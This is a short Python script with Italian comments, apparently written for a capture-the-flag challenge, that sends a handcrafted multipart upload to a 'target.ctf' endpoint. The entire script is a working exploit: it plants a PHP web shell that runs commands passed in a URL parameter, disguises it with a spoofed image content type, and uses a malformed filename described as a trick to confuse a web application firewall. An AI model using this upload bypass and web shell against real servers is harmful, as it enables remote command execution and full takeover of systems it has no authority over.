import requests

url = "http://target.ctf/upload_vuln"

boundary = "----CTFBoundaryHack123"

# Attenzione: GLI \r\n SONO VITALI E NON DEVONO ESSERE ALTERATI.
# NON usare le raw strings (r"...") qui, o gli \r\n verranno inviati come testo letterale!
payload = (
    f"--{boundary}\r\n"
    f'Content-Disposition: form-data; name="file"; filename="shell.php";.jpg"\r\n' # Trick per confondere il WAF
    f'Content-Type: image/jpeg\r\n'
    f'\r\n'
    f'<?php system($_GET["cmd"]); ?>\r\n'
    f"--{boundary}--\r\n"
)

headers = {
    "Content-Type": f"multipart/form-data; boundary={boundary}"
}

# Codifichiamo in byte prima di inviare
response = requests.post(url, data=payload.encode('utf-8'), headers=headers)
print(response.text)